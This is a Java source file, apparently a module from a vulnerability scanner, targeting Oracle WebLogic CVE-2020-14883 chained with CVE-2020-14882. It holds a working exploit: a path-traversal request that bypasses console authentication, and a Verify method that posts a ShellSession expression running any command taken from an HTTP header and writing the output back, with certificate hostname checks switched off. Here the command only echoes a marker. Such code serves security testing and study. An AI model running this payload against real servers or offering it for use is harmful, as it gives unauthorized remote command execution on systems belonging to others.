import java.io.IOException;
import java.util.concurrent.TimeUnit;
import javax.net.ssl.HostnameVerifier;
import javax.net.ssl.SSLSession;
import okhttp3.FormBody;
import okhttp3.OkHttpClient;
import okhttp3.Request;
import okhttp3.RequestBody;
import okhttp3.Response;

public class CVE_2020_14883 {
    private String name = "\u540e\u53f0RCE\u6f0f\u6d1e(CVE-2020-14883)";
    private String descript = "WebLogic\u540e\u53f0RCE\u914d\u5408CVE_2020_14882\u8fbe\u5230\u672a\u6388\u6743RCE\u7684\u76ee\u7684";
    private String code = "CVE-2020-14883";
    HostnameVerifier hostnameVerifier = new HostnameVerifier(){

        @Override
        public boolean verify(String hostname, SSLSession session) {
            return true;
        }
    };
    private final OkHttpClient okHttpClient = new OkHttpClient.Builder().connectTimeout(120L, TimeUnit.SECONDS).readTimeout(120L, TimeUnit.SECONDS).hostnameVerifier(this.hostnameVerifier).writeTimeout(120L, TimeUnit.SECONDS).build();

    public String Check(String target) throws IOException {
        String payloadUrl = target + "console/css/%2e%2e%2fconsole.portal";
        Request.Builder builder = new Request.Builder();
        Request request = builder.get().url(payloadUrl).build();
        try {
            Response response = this.okHttpClient.newCall(request).execute();
            if (response.code() == 200) {
                return "\u5b58\u5728\u672a\u6388\u6743\u6f0f\u6d1e\uff0c\u8bf7\u624b\u52a8Check\u547d\u4ee4\u6267\u884c" + this.name;
            }
            return "\u672a\u53d1\u73b0" + this.name;
        }
        catch (IOException e) {
            System.out.println(e.toString());
            return "Url \u8bf7\u6c42\u5931\u8d25\uff0c\u672a\u53d1\u73b0 " + this.name;
        }
    }

    public String Verify(String target, String callbackDomain) throws IOException {
        String marker = "art" + Long.toHexString(System.nanoTime());
        String cmd = "echo " + marker;
        String expr = "weblogic.work.ExecuteThread currentThread = (weblogic.work.ExecuteThread) java.lang.Thread.currentThread();"
                + "weblogic.work.WorkAdapter adapter = currentThread.getCurrentWork();"
                + "java.lang.reflect.Field field = adapter.getClass().getDeclaredField(\"connectionHandler\");"
                + "field.setAccessible(true);"
                + "Object obj = field.get(adapter);"
                + "weblogic.servlet.internal.ServletRequestImpl req = (weblogic.servlet.internal.ServletRequestImpl) obj.getClass().getMethod(\"getServletRequest\").invoke(obj);"
                + "String cmd = req.getHeader(\"cmd\");"
                + "String[] cmds = System.getProperty(\"os.name\").toLowerCase().contains(\"window\") ? new String[]{\"cmd.exe\", \"/c\", cmd} : new String[]{\"sh\", \"-c\", cmd};"
                + "if (cmd != null) {"
                + "String result = new java.util.Scanner(new java.lang.ProcessBuilder(cmds).start().getInputStream()).useDelimiter(\"\\\\A\").next();"
                + "weblogic.servlet.internal.ServletResponseImpl res = (weblogic.servlet.internal.ServletResponseImpl) req.getClass().getMethod(\"getResponse\").invoke(req);"
                + "res.getServletOutputStream().writeStream(new weblogic.xml.util.StringInputStream(result));"
                + "res.getServletOutputStream().flush();"
                + "res.getWriter().write(\"\");"
                + "}";
        String handle = "com.tangosol.coherence.mvel2.sh.ShellSession('" + expr + "')";
        RequestBody body = new FormBody.Builder().add("_nfpb", "true").add("_pageLabel", "").add("handle", handle).build();
        String url = target + "console/css/%2e%2e%2fconsole.portal";
        OkHttpClient client = new OkHttpClient.Builder().connectTimeout(8L, TimeUnit.SECONDS).readTimeout(20L, TimeUnit.SECONDS).hostnameVerifier(this.hostnameVerifier).build();
        Request request = new Request.Builder().url(url).post(body).addHeader("cmd", cmd).build();
        try {
            Response response = client.newCall(request).execute();
            String resBody = response.body() == null ? "" : response.body().string();
            if (resBody.contains(marker)) {
                return "\u5df2\u9a8c\u8bc1\uff1aconsole.portal \u56de\u663e\u547d\u4ee4\u6267\u884c\u7ed3\u679c\uff0c\u5b58\u5728 CVE-2020-14883";
            }
            return "\u672a\u786e\u8ba4\uff1a\u8bf7\u6c42\u8fd4\u56de HTTP " + response.code() + "\uff0c\u672a\u56de\u663e\u547d\u4ee4\u7ed3\u679c\uff08\u53ef\u80fd\u5df2\u4fee\u590d\u6216 handle \u4e0d\u53ef\u7528\uff09";
        }
        catch (IOException e) {
            System.out.println(e.toString());
            return "Url \u8bf7\u6c42\u5931\u8d25\uff0c\u672a\u786e\u8ba4 " + this.name;
        }
    }

    public static void main(String[] args) throws IOException {
        CVE_2020_14883 c = new CVE_2020_14883();
        System.out.println(c.Check("http://127.0.0.1:7001/"));
    }
}
